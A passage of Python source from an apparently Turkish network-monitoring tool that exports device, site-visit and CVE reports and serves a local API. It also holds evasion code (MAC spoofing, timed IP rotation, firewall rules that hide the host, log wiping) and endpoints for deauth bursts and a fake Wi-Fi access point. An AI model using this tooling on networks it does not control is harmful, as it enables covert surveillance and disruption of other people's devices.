        t_cell.font = font_banner
        s_cell.font = font_sub
        t_cell.alignment = Alignment(horizontal="left", vertical="center", indent=1)
        s_cell.alignment = Alignment(horizontal="left", vertical="center", indent=1)
        for r_i in (1, 2):
            for c_i in range(1, n_cols + 1):
                ws.cell(row=r_i, column=c_i).fill = navy_fill
        ws.row_dimensions[1].height = 27
        ws.row_dimensions[2].height = 19
        ws.row_dimensions[3].height = 8
        start_row = 4

    ws.row_dimensions[start_row].height = 25
    for col_idx, h_title in enumerate(headers, start=1):
        cell = ws.cell(row=start_row, column=col_idx, value=h_title)
        cell.fill = hdr_fill
        cell.font = font_hdr
        cell.alignment = Alignment(horizontal="center", vertical="center", wrap_text=True)
        cell.border = hdr_border

    data_start = start_row + 1
    mono_cols = {1, 4, 6, 11, 13, 14, 15, 16, 19, 21, 22, 23, 24} if n_cols >= 20 else set()

    for idx_offset, vals in enumerate(rows_2d):
        r_idx = data_start + idx_offset
        ws.row_dimensions[r_idx].height = 22
        rf = zebra_fill if r_idx % 2 == 0 else white_fill
        for c_idx, val in enumerate(vals, start=1):
            c = ws.cell(row=r_idx, column=c_idx, value=val)
            c.border = cell_border
            c.fill = rf
            if c_idx == 2 and n_cols >= 20:
                c.font = font_bold
            elif c_idx in mono_cols:
                c.font = font_mono
            else:
                c.font = font_body
            if c_idx in num_formats and isinstance(val, (int, float)):
                c.number_format = num_formats[c_idx]
            if c_idx in center_cols:
                c.alignment = Alignment(horizontal="center", vertical="center")
            else:
                c.alignment = Alignment(horizontal="left", vertical="center", wrap_text=True)

    last_data_row = max(data_start, data_start + len(rows_2d) - 1)
    freeze_col = "C" if n_cols >= 20 else "A"
    ws.freeze_panes = f"{freeze_col}{data_start}"

    if add_filter and len(headers) > 0:
        last_col_let = _col_name(len(headers))
        ws.auto_filter.ref = f"A{start_row}:{last_col_let}{last_data_row}"

    for c_idx in range(1, n_cols + 1):
        col_letter = _col_name(c_idx)
        vals_len = [len(str(ws.cell(row=r_i, column=c_idx).value or "")) for r_i in range(start_row, last_data_row + 1)]
        max_len = max(vals_len) if vals_len else 12
        ws.column_dimensions[col_letter].width = min(44, max(14, max_len + 4))


def export_session_audit_xlsx():
    """Tüm cihazları, özet metrikleri, ziyaret edilen siteleri ve CVE kayıtlarını yüksek okunurluklu Excel (.xlsx) olarak üretir."""
    rows = _build_session_audit_rows()
    headers = [
        "IP Adresi", "Cihaz Adı", "Cihaz Türü", "MAC Adresi", "Üretici",
        "Hostname", "Seri No", "Ağ Bölgesi", "Durum", "Giriş/Çıkış Geçmişi",
        "Kontrol Modu", "Açık Portlar", "Servis & Sürüm",
        "Ping (ms)", "İndirme (Kbps)", "Yükleme (Kbps)", "Toplam Veri (Bayt)",
        "Son Site", "Ziyaret Edilen Siteler", "Harici IP'ler",
        "Engelli Siteler", "Açık CVE", "İlk Görülme", "Son Görülme", "Denetim Saati"
    ]
    row_keys = [
        "ip", "display_name", "device_type", "mac", "vendor",
        "hostname", "serial_number", "network_zone", "connection_status", "status_history",
        "control_mode", "ports", "versions",
        "ping_ms", "down_kbps", "up_kbps", "total_bytes",
        "current_site", "recent_sites", "remote_ips",
        "blocked_domains", "open_cves", "first_seen", "last_seen", "audit_scanned_at"
    ]
    dev_2d = []
    for item in rows:
        vals = []
        for k in row_keys:
            v = item.get(k, "")
            if k in ("down_kbps", "up_kbps"):
                try:
                    v = float(v)
                except Exception:
                    v = 0.0
            elif k in ("total_bytes", "open_cves"):
                try:
                    v = int(v)
                except Exception:
                    v = 0
            vals.append(v)
        dev_2d.append(vals)

    dns_2d = [
        [s.get("time", ""), s.get("ip", ""), s.get("device_name", ""),
         s.get("site", ""), s.get("brand", ""), s.get("raw_domain", ""), s.get("proto", "")]
        for s in list(DNS_LOGS) if not s.get("is_noise")
    ]
    v_2d = [
        [v.get("created_at", ""), v.get("ip", ""), v.get("mac", ""), v.get("port", ""),
         v.get("service", ""), v.get("version", ""), v.get("cve", ""),
         v.get("severity", ""), v.get("status", ""), v.get("note", "")]
        for v in load_vulns()
    ]

    if HAS_OPENPYXL:
        wb = openpyxl.Workbook()

        ws_sum = wb.active
        ws_sum.title = "Özet"
        data_start = 5
        last_r = max(data_start, data_start + len(dev_2d) - 1)
        sum_rows = [
            ["Rapor Zamanı", datetime.now().strftime("%Y-%m-%d %H:%M:%S")],
            ["Toplam Kayıtlı Cihaz", f"=COUNTA('Tüm Cihazlar'!A{data_start}:A{last_r})"],
            ["Şu An Ağda Aktif Cihaz", f"=COUNTIF('Tüm Cihazlar'!H{data_start}:H{last_r},\"*Aktif*\")"],
            ["Sahte Wi-Fi Cihazı", f"=COUNTIF('Tüm Cihazlar'!G{data_start}:G{last_r},\"*Sahte Wi-Fi*\")"],
            ["Toplam Veri (Bayt)", f"=SUM('Tüm Cihazlar'!P{data_start}:P{last_r})"],
            ["Toplam Açık CVE", f"=SUM('Tüm Cihazlar'!U{data_start}:U{last_r})"],
        ]
        _style_sheet(
            ws_sum, ["Metrik", "Değer"], sum_rows,
            center_cols={2}, add_filter=False,
            title_text="NETGUARD SOC v5.0 — DENETİM ÖZETİ",
            subtitle_text="Oturum geneli cihaz, trafik ve zafiyet metrikleri"
        )
        ws_sum[f"B{data_start + 4}"].number_format = "#,##0"
        ws_sum[f"B{data_start + 5}"].number_format = "#,##0"

        ws_dev_tmp = wb.create_sheet(title="Tüm Cihazlar")
        if len(dev_2d) > 0:
            _style_sheet(
                ws_dev_tmp, headers, dev_2d,
                center_cols={1, 4, 8, 10, 13, 14, 15, 16, 21, 22, 23, 24},
                num_formats={14: "0.0", 15: "0.0", 16: "#,##0", 21: "#,##0"},
                title_text="TÜM CİHAZLAR — AĞ VE SERVİS ENVANTERİ",
                subtitle_text="Ağa giren ve çıkan tüm cihazların port, sürüm, trafik, site ve CVE detayları"
            )
            green_fill = PatternFill(start_color="DCFCE7", end_color="DCFCE7", fill_type="solid")
            green_font = Font(name="Calibri", size=10, bold=True, color="166534")
            ws_dev_tmp.conditional_formatting.add(
                f"H{data_start}:H{last_r}",
                CellIsRule(operator="containsText", formula=['"Aktif"'], fill=green_fill, font=green_font)
            )
            dv_st = DataValidation(type="list", formula1='"Ağda (Aktif),Ağdan Çıktı / Pasif"', allow_blank=True)
            ws_dev_tmp.add_data_validation(dv_st)
            dv_st.add(f"H{data_start}:H{last_r}")

            ch = BarChart()
            ch.type = "col"
            ch.title = "Cihaz Bazlı Toplam Veri (Bayt)"
            ch.add_data(Reference(ws_dev_tmp, min_col=16, min_row=data_start - 1, max_row=last_r), titles_from_data=True)
            ch.set_categories(Reference(ws_dev_tmp, min_col=2, min_row=data_start, max_row=last_r))
            ch.legend = None
            ch.width = 18
            ch.height = 9.5
            ws_sum.add_chart(ch, "A13")
        else:
            _style_sheet(
                ws_dev_tmp, headers, dev_2d,
                center_cols={1, 4, 8, 10, 13, 14, 15, 16, 21, 22, 23, 24},
                title_text="TÜM CİHAZLAR — AĞ VE SERVİS ENVANTERİ",
                subtitle_text="Henüz cihaz kaydı bulunmuyor"
            )

        ws_dns = wb.create_sheet(title="Ziyaret Edilen Siteler")
        _style_sheet(
            ws_dns,
            ["Saat", "IP Adresi", "Cihaz", "Site", "Platform", "Ham Alan Adı", "Durum/Protokol"],
            dns_2d,
            center_cols={1, 2, 7},
            title_text="ZİYARET EDİLEN SİTELER",
            subtitle_text="DPI / DNS / TLS SNI üzerinden sadeleştirilmiş site erişimleri"
        )

        ws_v = wb.create_sheet(title="Zafiyet ve Yama")
        _style_sheet(
            ws_v,
            ["Tarih", "IP", "MAC", "Port", "Servis", "Sürüm", "CVE", "Risk", "Durum", "Not"],
            v_2d,
            center_cols={2, 4, 7, 8, 9},
            title_text="ZAFİYET VE YAMA TAKİBİ",
            subtitle_text="Tespit edilen CVE kayıtları, risk seviyeleri ve yama durumları"
        )

        out_buf = io.BytesIO()
        wb.save(out_buf)
        return out_buf.getvalue()

    return _build_minimal_xlsx([
        ("Özet", ["Metrik", "Değer"], [
            ["Rapor Zamanı", datetime.now().strftime("%Y-%m-%d %H:%M:%S")],
            ["Toplam Kayıtlı Cihaz", len(dev_2d)],
            ["Şu An Ağda Aktif Cihaz", sum(1 for r in rows if "Aktif" in str(r.get("connection_status", "")))],
            ["Sahte Wi-Fi Cihazı", sum(1 for r in rows if "Sahte Wi-Fi" in str(r.get("network_zone", "")))],
            ["Toplam Açık CVE", sum(int(r.get("open_cves") or 0) for r in rows)],
        ]),
        ("Tüm Cihazlar", headers, dev_2d),
        ("Ziyaret Edilen Siteler", ["Saat", "IP Adresi", "Cihaz", "Site", "Platform", "Ham Alan Adı", "Durum/Protokol"], dns_2d),
        ("Zafiyet ve Yama", ["Tarih", "IP", "MAC", "Port", "Servis", "Sürüm", "CVE", "Risk", "Durum", "Not"], v_2d),
    ])


EPHEMERAL_MODE = False
LOW_NOISE_MODE = False


def cleanup_ephemeral_logs():
    """--ephemeral aktifse oturum sonunda diske yazılan log/envanter dosyalarını temizler."""
    if not EPHEMERAL_MODE:
        return
    for p in (
        SESSION_FILE,
        AUDIT_STATE_FILE,
        os.path.join(LOG_DIR, "events.log"),
        os.path.join(LOG_DIR, "traffic_log.csv"),
        CTX.get("scanner").json_path if CTX.get("scanner") else os.path.join(LOG_DIR, "devices.json"),
    ):
        try:
            if p and os.path.exists(p):
                os.remove(p)
        except Exception:
            pass


STEALTH_STATE = {
    "enabled": False,
    "ping_hidden": False,
    "netbios_disabled": False,
    "mac_spoofed": False,
    "ip_rotate": False,
    "ip_rotate_interval": 45,
    "spoofed_mac": "",
    "original_mac": "",
    "last_msg": "Gizlenme kapalı",
}


def _random_unicast_mac():
    # Locally administered unicast MAC (second hex digit '2', '6', 'A', or 'E')
    b0 = (random.randint(0, 63) << 2) | 0x02
    rest = [random.randint(0, 255) for _ in range(5)]
    return "-".join(f"{x:02X}" for x in [b0] + rest)


def _apply_windows_mac_spoof(iface: str, target_hex: Optional[str]) -> str:
    """
    Windows'ta önce Set-NetAdapter -MacAddress dener; sürücü reddederse Registry
    NetworkAddress anahtarını yazıp adaptörü yeniden başlatır (Restart-NetAdapter).
    target_hex=None verildiğinde MAC adresini donanım varsayılanına döndürür.
    """
    safe_iface = iface.replace("'", "''")
    if target_hex:
        ps_script = f"""
        $ad = Get-NetAdapter -Name '{safe_iface}' -ErrorAction SilentlyContinue
        if (-not $ad) {{ exit 1 }}
        Set-NetAdapter -Name $ad.Name -MacAddress '{target_hex}' -Confirm:$false -ErrorAction SilentlyContinue
        Start-Sleep -Milliseconds 900
        $ad2 = Get-NetAdapter -Name '{safe_iface}' -ErrorAction SilentlyContinue
        $cur = ($ad2.MacAddress -replace '[:-]','').ToUpper()
        if ($cur -ne '{target_hex.upper()}') {{
            $guid = $ad.InterfaceGuid
            $base = 'HKLM:\SYSTEM\CurrentControlSet\Control\Class\{{4d36e972-e325-11ce-bfc1-08002be10318}}'
            Get-ChildItem $base -ErrorAction SilentlyContinue | ForEach-Object {{
                $p = Get-ItemProperty $_.PSPath -ErrorAction SilentlyContinue
                if ($p.NetCfgInstanceId -eq $guid) {{
                    New-ItemProperty -Path $_.PSPath -Name 'NetworkAddress' -Value '{target_hex.upper()}' -PropertyType String -Force | Out-Null
                }}
            }}
            Restart-NetAdapter -Name $ad.Name -Confirm:$false -ErrorAction SilentlyContinue
            Start-Sleep -Seconds 2
        }}
        $ad3 = Get-NetAdapter -Name '{safe_iface}' -ErrorAction SilentlyContinue
        Write-Output ($ad3.MacAddress)
        """
    else:
        ps_script = f"""
        $ad = Get-NetAdapter -Name '{safe_iface}' -ErrorAction SilentlyContinue
        if (-not $ad) {{ exit 1 }}
        $guid = $ad.InterfaceGuid
        $base = 'HKLM:\SYSTEM\CurrentControlSet\Control\Class\{{4d36e972-e325-11ce-bfc1-08002be10318}}'
        Get-ChildItem $base -ErrorAction SilentlyContinue | ForEach-Object {{
            $p = Get-ItemProperty $_.PSPath -ErrorAction SilentlyContinue
            if ($p.NetCfgInstanceId -eq $guid) {{
                Remove-ItemProperty -Path $_.PSPath -Name 'NetworkAddress' -ErrorAction SilentlyContinue
            }}
        }}
        Set-NetAdapter -Name $ad.Name -ResetMacAddress -Confirm:$false -ErrorAction SilentlyContinue
        Restart-NetAdapter -Name $ad.Name -Confirm:$false -ErrorAction SilentlyContinue
        Start-Sleep -Seconds 2
        $ad3 = Get-NetAdapter -Name '{safe_iface}' -ErrorAction SilentlyContinue
        Write-Output ($ad3.MacAddress)
        """
    return run(["powershell", "-NoProfile", "-Command", ps_script], timeout=14).strip()



_ROTATE_STOP = threading.Event()
_ROTATE_THREAD = None
_ROTATE_LOCK = threading.Lock()


def rotate_ip_once(iface: str):
    """Arayüzde DHCP yenileme / yeni IP talebi tetikler ve Scanner/Inspector IP bilgisini günceller."""
    sc = CTX.get("scanner")
    insp = CTX.get("inspector")
    if not iface:
        return False, "Arayüz belirtilmedi"
    try:
        if IS_WIN:
            safe_if = iface.replace("'", "''")
            ps_dhcp = (
                f"$ad = Get-NetAdapter -Name '{safe_if}' -ErrorAction SilentlyContinue; "
                "if($ad){ "
                "  $ipif = Get-NetIPInterface -InterfaceIndex $ad.ifIndex -AddressFamily IPv4 -ErrorAction SilentlyContinue; "
                "  if($ipif -and $ipif.Dhcp -eq 'Enabled'){ "
                "    ipconfig /release | Out-Null; Start-Sleep -Milliseconds 600; ipconfig /renew | Out-Null "
                "  } "
                "}"
            )
            run(["powershell", "-NoProfile", "-Command", ps_dhcp], timeout=12)
        else:
            run(["dhclient", "-r", iface], timeout=6)
            run(["dhclient", iface], timeout=8)

        cur_info = iface_info(name=iface)
        new_ip = cur_info[1] if cur_info else ""
        new_mac = (cur_info[3] if cur_info else "").upper().replace(":", "-")
        if new_ip:
            if sc:
                sc.own_ip = new_ip
                if new_mac:
                    sc.own_mac = new_mac
            if insp:
                insp.own_ip = new_ip
                if new_mac:
                    insp.own_mac = new_mac.replace("-", ":").lower()
            add_event("bilgi", f"IP rotasyonu tamamlandı ({iface}): Yeni IP = {new_ip}")
            return True, f"Yeni IP: {new_ip}"
        return False, "Yeni IP alınamadı"
    except Exception as e:
        return False, f"IP rotasyon hatası: {e}"


def set_ip_rotation_loop(enable: bool, interval_sec: int = 45):
    """Sürekli IP değiştirme döngüsünü açar/kapatır; takip ve pasif dinleme kesintisiz sürer."""
    global _ROTATE_THREAD
    with _ROTATE_LOCK:
        if not enable:
            _ROTATE_STOP.set()
            STEALTH_STATE["ip_rotate"] = False
            add_event("bilgi", "Sürekli IP değiştirme durduruldu.")
            return True, "IP rotasyonu durduruldu"

        _ROTATE_STOP.clear()
        STEALTH_STATE["ip_rotate"] = True
        STEALTH_STATE["ip_rotate_interval"] = max(15, int(interval_sec or 45))

        def _loop():
            while not _ROTATE_STOP.is_set():
                wait_s = STEALTH_STATE.get("ip_rotate_interval", 45)
                if _ROTATE_STOP.wait(wait_s):
                    break
                if not STEALTH_STATE.get("ip_rotate"):
                    break
                tr_ref = CTX.get("traffic")
                if tr_ref and tr_ref.iface:
                    rotate_ip_once(tr_ref.iface)

        if not _ROTATE_THREAD or not _ROTATE_THREAD.is_alive():
            _ROTATE_THREAD = threading.Thread(target=_loop, daemon=True)
            _ROTATE_THREAD.start()
        add_event("bilgi", f"Sürekli IP değiştirme aktif (her {STEALTH_STATE['ip_rotate_interval']} sn) · Takip sürüyor")
        return True, f"Sürekli IP değiştirme aktif ({STEALTH_STATE['ip_rotate_interval']} sn)"


def set_stealth_mode(enable: bool, spoof_mac: bool = False):
    """Çalışılan makineyi ağ keşiflerine/ping'e karşı tamamen pasif moda alır veya geri yükler."""
    tr = CTX.get("traffic")
    sc = CTX.get("scanner")
    insp = CTX.get("inspector")
    iface = tr.iface if tr else None

    if enable:
        if IS_WIN:
            fw_cmd = (
                "Remove-NetFirewallRule -DisplayName 'NetGuard_Stealth_*' -ErrorAction SilentlyContinue; "
                "New-NetFirewallRule -DisplayName 'NetGuard_Stealth_Ping' -Direction Inbound -Protocol ICMPv4 -IcmpType 8 -Action Block | Out-Null; "
                "New-NetFirewallRule -DisplayName 'NetGuard_Stealth_Ping6' -Direction Inbound -Protocol ICMPv6 -IcmpType 128 -Action Block | Out-Null; "
                "New-NetFirewallRule -DisplayName 'NetGuard_Stealth_LLMNR_In' -Direction Inbound -Protocol UDP -LocalPort 5355 -Action Block -ErrorAction SilentlyContinue | Out-Null; "
                "New-NetFirewallRule -DisplayName 'NetGuard_Stealth_LLMNR_Out' -Direction Outbound -Protocol UDP -RemotePort 5355 -Action Block -ErrorAction SilentlyContinue | Out-Null; "
                "New-NetFirewallRule -DisplayName 'NetGuard_Stealth_mDNS_In' -Direction Inbound -Protocol UDP -LocalPort 5353 -Action Block -ErrorAction SilentlyContinue | Out-Null; "
                "New-NetFirewallRule -DisplayName 'NetGuard_Stealth_mDNS_Out' -Direction Outbound -Protocol UDP -RemotePort 5353 -Action Block -ErrorAction SilentlyContinue | Out-Null; "
                "New-NetFirewallRule -DisplayName 'NetGuard_Stealth_NBNS_In' -Direction Inbound -Protocol UDP -LocalPort 137-138 -Action Block -ErrorAction SilentlyContinue | Out-Null; "
                "New-NetFirewallRule -DisplayName 'NetGuard_Stealth_NBNS_Out' -Direction Outbound -Protocol UDP -RemotePort 137-138 -Action Block -ErrorAction SilentlyContinue | Out-Null; "
                "New-NetFirewallRule -DisplayName 'NetGuard_Stealth_WSD_In' -Direction Inbound -Protocol UDP -LocalPort 3702 -Action Block -ErrorAction SilentlyContinue | Out-Null; "
                "New-NetFirewallRule -DisplayName 'NetGuard_Stealth_WSD_Out' -Direction Outbound -Protocol UDP -RemotePort 3702 -Action Block -ErrorAction SilentlyContinue | Out-Null"
            )
            run(["powershell", "-NoProfile", "-Command", fw_cmd], timeout=8)
            nb_cmd = (
                "Get-CimInstance Win32_NetworkAdapterConfiguration -Filter 'IPEnabled=True' | "
                "ForEach-Object { $_ | Invoke-CimMethod -MethodName SetTcpipNetbios -Arguments @{TcpipNetbiosOptions=[uint32]2} | Out-Null }"
            )
            run(["powershell", "-NoProfile", "-Command", nb_cmd], timeout=5)
        else:
            run(["sysctl", "-w", "net.ipv4.icmp_echo_ignore_all=1"], timeout=3)

        mac_msg = ""
        if spoof_mac and IS_WIN and iface:
            orig = (sc.own_mac if sc else "") or ""
            new_mac = _random_unicast_mac()
            clean_hex = new_mac.replace("-", "")
            _apply_windows_mac_spoof(iface, clean_hex)
            cur_info = iface_info(name=iface)
            actual_mac = (cur_info[3] if cur_info else "").upper().replace(":", "-")
            actual_ip = cur_info[1] if cur_info else (sc.own_ip if sc else "")
            if actual_mac and actual_mac == new_mac.upper():
                STEALTH_STATE["mac_spoofed"] = True
                STEALTH_STATE["spoofed_mac"] = new_mac
                if orig:
                    STEALTH_STATE["original_mac"] = orig
                if sc:
                    sc.own_mac = actual_mac
                    if actual_ip:
                        sc.own_ip = actual_ip
                if insp:
                    insp.own_mac = actual_mac.replace("-", ":").lower()
                    if actual_ip:
                        insp.own_ip = actual_ip
                    insp.restart_sniffer()
                mac_msg = f" · Geçici MAC: {new_mac} (Doğrulandı)"
            else:
                STEALTH_STATE["mac_spoofed"] = False
                STEALTH_STATE["spoofed_mac"] = ""
                if insp:
                    insp.restart_sniffer()
                mac_msg = " · MAC maskeleme donanım/sürücü tarafından engellendi"
                add_event("uyarı", f"MAC MASKELEME REDDEDİLDİ: '{iface}' sürücüsü donanım MAC değişimine izin vermedi (Mevcut: {actual_mac or orig or '-'})")

        STEALTH_STATE.update({
            "enabled": True,
            "ping_hidden": True,
            "netbios_disabled": IS_WIN,
            "last_msg": f"Tam pasif gizlenme aktif (ICMP/LLMNR/mDNS/NetBIOS/WSD kapalı · Aktif tarama/ping durduruldu · Pasif dinleme açık{mac_msg})",
        })
        add_event("bilgi", f"GİZLİLİK MODU AKTİF: Tüm aktif tarama/ping durduruldu, pasif dinleme sürüyor{mac_msg}")
        return True, STEALTH_STATE["last_msg"]
    else:
        if IS_WIN:
            run([
                "powershell", "-NoProfile", "-Command",
                "Remove-NetFirewallRule -DisplayName 'NetGuard_Stealth_*' -ErrorAction SilentlyContinue"
            ], timeout=5)
            nb_restore = (
                "Get-CimInstance Win32_NetworkAdapterConfiguration -Filter 'IPEnabled=True' | "
                "ForEach-Object { $_ | Invoke-CimMethod -MethodName SetTcpipNetbios -Arguments @{TcpipNetbiosOptions=[uint32]0} | Out-Null }"
            )
            run(["powershell", "-NoProfile", "-Command", nb_restore], timeout=5)
        else:
            run(["sysctl", "-w", "net.ipv4.icmp_echo_ignore_all=0"], timeout=3)

        if STEALTH_STATE.get("mac_spoofed") and IS_WIN and iface:
            _apply_windows_mac_spoof(iface, None)
            cur_info = iface_info(name=iface)
            restored_mac = (cur_info[3] if cur_info else (STEALTH_STATE.get("original_mac") or "")).upper().replace(":", "-")
            restored_ip = cur_info[1] if cur_info else (sc.own_ip if sc else "")
            if sc and restored_mac:
                sc.own_mac = restored_mac
                if restored_ip:
                    sc.own_ip = restored_ip
            if insp:
                if restored_mac:
                    insp.own_mac = restored_mac.replace("-", ":").lower()
                if restored_ip:
                    insp.own_ip = restored_ip
                insp.restart_sniffer()

        _ROTATE_STOP.set()
        STEALTH_STATE.update({
            "enabled": False,
            "ping_hidden": False,
            "netbios_disabled": False,
            "mac_spoofed": False,
            "ip_rotate": False,
            "spoofed_mac": "",
            "last_msg": "Gizlenme kapatıldı (normal ağ görünürlüğü ve aktif tarama geri yüklendi)",
        })
        add_event("bilgi", "GİZLİLİK MODU KAPATILDI: Normal ağ görünürlüğü geri yüklendi")
        return True, STEALTH_STATE["last_msg"]


def _is_loopback_host(host):
    """Return True only for localhost or an IP address assigned to loopback."""
    value = str(host or "").strip().lower()
    if value == "localhost":
        return True
    try:
        return ipaddress.ip_address(value).is_loopback
    except ValueError:
        return False


def _is_local_web_request(headers):
    """Reject non-loopback Host headers and cross-origin browser requests."""
    host_header = str(headers.get("Host", "")).strip()
    if not host_header:
        return False
    try:
        parsed_host = urlsplit("//" + host_header)
        hostname = parsed_host.hostname
        if not hostname or not _is_loopback_host(hostname):
            return False
        origin = headers.get("Origin")
        if origin:
            parsed_origin = urlsplit(origin)
            if parsed_origin.scheme not in ("http", "https"):
                return False
            if parsed_origin.netloc.lower() != host_header.lower():
                return False
            if not parsed_origin.hostname or not _is_loopback_host(parsed_origin.hostname):
                return False
        return True
    except (TypeError, ValueError):
        return False


# Optional read-only Suricata IDS feed. The main app works without the adapter.
try:
    from dedektifx_event_store import configured_archive as external_ids_status
except ImportError:
    def external_ids_status():
        return {"ok": False, "configured": False, "source": "suricata", "alerts": []}


# Read-only security research tool registry (never executes external tooling).
from dedektifx_tools import catalog as security_tool_catalog


# Read-only import of findings from the user's own authorized ZAP report.
from dedektifx_zap import configured_status as zap_report_status


# Host-owned hotspot telemetry (local interface counters only).
from dedektifx_hotspot_monitor import hotspot_status as dx_hotspot_status


from dedektifx_http_security import is_loopback_bind, request_denial


from dedektifx_pcap import configured_status as pcap_summary_status


class Handler(BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def _send(self, code, body, ctype, extra_headers=None):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        if extra_headers:
            for k, v in extra_headers.items():
                self.send_header(k, v)
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        if not _is_local_web_request(self.headers):
            self._send(403, b"Local access only", "text/plain; charset=utf-8")
            return
        denial = request_denial("GET", self.headers, client_ip=self.client_address[0])
        if denial:
            self._send(denial[0], json.dumps({"ok": False, "error": denial[1]}).encode("utf-8"),
                       "application/json; charset=utf-8")
            return
        path = self.path.split("?")[0]
        try:
            if path == "/":
                self._send(200, DASHBOARD_HTML.encode("utf-8"),
                           "text/html; charset=utf-8")
            elif path == "/api/data":
                body = json.dumps(api_data(), ensure_ascii=False)
                self._send(200, body.encode("utf-8"),
                           "application/json; charset=utf-8")
            elif path == "/api/hotspot_traffic":
                body = json.dumps(dx_hotspot_status(CTX.get("fake_wifi")), ensure_ascii=False).encode("utf-8")
                self._send(200, body, "application/json; charset=utf-8")
            elif path == "/api/zap_findings":
                body = json.dumps(zap_report_status(), ensure_ascii=False).encode("utf-8")
                self._send(200, body, "application/json; charset=utf-8")
            elif path == "/api/security_tools":
                body = json.dumps(security_tool_catalog(), ensure_ascii=False).encode("utf-8")
                self._send(200, body, "application/json; charset=utf-8")
            elif path == "/api/pcap_summary":
                body = json.dumps(pcap_summary_status(), ensure_ascii=False).encode("utf-8")
                self._send(200, body, "application/json; charset=utf-8")
            elif path == "/api/ids_external":
                body = json.dumps(external_ids_status(), ensure_ascii=False).encode("utf-8")
                self._send(200, body, "application/json; charset=utf-8")
            elif path == "/api/session_audit":
                payload_out = {
                    "running": FULL_AUDIT_STATE.get("running", False),
                    "progress": FULL_AUDIT_STATE.get("progress", 0),
                    "total": FULL_AUDIT_STATE.get("total", 0),
                    "current_ip": FULL_AUDIT_STATE.get("current_ip", ""),
                    "last_completed": FULL_AUDIT_STATE.get("last_completed"),
                    "rows": _build_session_audit_rows(),
                }
                body = json.dumps(payload_out, ensure_ascii=False)
                self._send(200, body.encode("utf-8"),
                           "application/json; charset=utf-8")
            elif path == "/api/export_session_audit.xlsx":
                xlsx_bytes = export_session_audit_xlsx()
                ctype = "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
                fname = "netguard_tum_cihazlar_denetim.xlsx"
                self._send(200, xlsx_bytes, ctype,
                           {"Content-Disposition": f"attachment; filename={fname}"})
            elif path == "/api/export_devices.csv":
                data_csv = export_devices_csv()
                self._send(200, data_csv, "text/csv; charset=utf-8",
                           {"Content-Disposition": "attachment; filename=netguard_cihaz_listesi.csv"})
            elif path == "/api/export_dns.csv":
                data_csv = export_dns_csv()
                self._send(200, data_csv, "text/csv; charset=utf-8",
                           {"Content-Disposition": "attachment; filename=netguard_ziyaret_edilen_siteler.csv"})
            elif path == "/api/export_vulns.csv":
                data_csv = export_vulns_csv()
                self._send(200, data_csv, "text/csv; charset=utf-8",
                           {"Content-Disposition": "attachment; filename=netguard_zafiyet_yama_raporu.csv"})
            else:
                self._send(404, b"Not found", "text/plain")
        except (BrokenPipeError, ConnectionError):
            pass
        except Exception as e:
            try:
                self._send(500, str(e).encode("utf-8"), "text/plain")
            except Exception:
                pass

    def do_POST(self):
        if not _is_local_web_request(self.headers) or not self.headers.get("Origin"):
            self._send(403, b"Local same-origin requests only", "text/plain; charset=utf-8")
            return
        denial = request_denial("POST", self.headers, client_ip=self.client_address[0])
        if denial:
            self.close_connection = True
            self._send(denial[0], json.dumps({"ok": False, "error": denial[1]}).encode("utf-8"),
                       "application/json; charset=utf-8")
            return
        path = self.path.split("?")[0]
        try:
            length = int(self.headers.get("Content-Length", 0))
            payload = json.loads(self.rfile.read(length).decode("utf-8")) if length else {}
            insp = CTX.get("inspector")
            fw = CTX.get("fake_wifi")

            if path == "/api/device_mode" and insp:
                ok, msg = insp.set_mode(payload.get("ip"), payload.get("mac", ""), payload.get("mode", "normal"))
                res = json.dumps({"ok": ok, "msg": msg}, ensure_ascii=False).encode("utf-8")
                self._send(200 if ok else 400, res, "application/json; charset=utf-8")
            elif path == "/api/deauth" and insp:
                ok, msg = insp.send_deauth_burst(payload.get("mac", ""), payload.get("bssid"))
                res = json.dumps({"ok": ok, "msg": msg}, ensure_ascii=False).encode("utf-8")
                self._send(200 if ok else 400, res, "application/json; charset=utf-8")
            elif path == "/api/deep_scan":
                ip = payload.get("ip", "")
                data = deep_scan_device(ip)
                res = json.dumps({"ok": True, "data": data}, ensure_ascii=False).encode("utf-8")
                self._send(200, res, "application/json; charset=utf-8")
            elif path == "/api/domain_block" and insp:
                ok, msg = insp.toggle_domain_block(payload.get("ip"), payload.get("domain", ""), payload.get("action", "add"))
                res = json.dumps({"ok": ok, "msg": msg}, ensure_ascii=False).encode("utf-8")
                self._send(200 if ok else 400, res, "application/json; charset=utf-8")
            elif path == "/api/fake_wifi" and fw:
                action = payload.get("action", "status")
                if action == "start":
                    ok, msg = fw.start(payload.get("ssid", ""), payload.get("password", ""))
                elif action == "stop":
                    ok, msg = fw.stop()
                else:
                    ok, msg = True, "Durum güncellendi"
                st = fw.get_status()
                res = json.dumps({"ok": ok, "msg": msg, "status": st}, ensure_ascii=False).encode("utf-8")
                self._send(200 if ok else 400, res, "application/json; charset=utf-8")
            elif path == "/api/device_alias":
                save_alias(payload.get("mac", ""), payload.get("alias", ""))
                res = json.dumps({"ok": True, "msg": "Cihaz adı kaydedildi"}, ensure_ascii=False).encode("utf-8")
                self._send(200, res, "application/json; charset=utf-8")
            elif path == "/api/device_type":
                save_device_type(payload.get("mac", ""), payload.get("device_type", ""))
                res = json.dumps({"ok": True, "msg": "Cihaz türü kaydedildi"}, ensure_ascii=False).encode("utf-8")
                self._send(200, res, "application/json; charset=utf-8")
            elif path == "/api/wol":
                ok, msg = send_wol(payload.get("mac", ""))
                res = json.dumps({"ok": ok, "msg": msg}, ensure_ascii=False).encode("utf-8")
                self._send(200 if ok else 400, res, "application/json; charset=utf-8")
            elif path == "/api/cve_search":
                q = payload.get("query", "")
                ok, msg, total, items = search_nvd_cves(q, limit=8)
                res = json.dumps({
                    "ok": ok, "msg": msg, "query": q, "total": total, "items": items
                }, ensure_ascii=False).encode("utf-8")
                self._send(200 if ok else 502, res, "application/json; charset=utf-8")
            elif path == "/api/vulns":
                action = payload.get("action", "add")
                if action == "add":
                    rec = add_vuln_record(
                        payload.get("ip", ""), payload.get("mac", ""),
                        payload.get("port", ""), payload.get("service", ""),
                        payload.get("version", ""), payload.get("cve", ""),
                        payload.get("severity", "Orta"), payload.get("note", "")
                    )
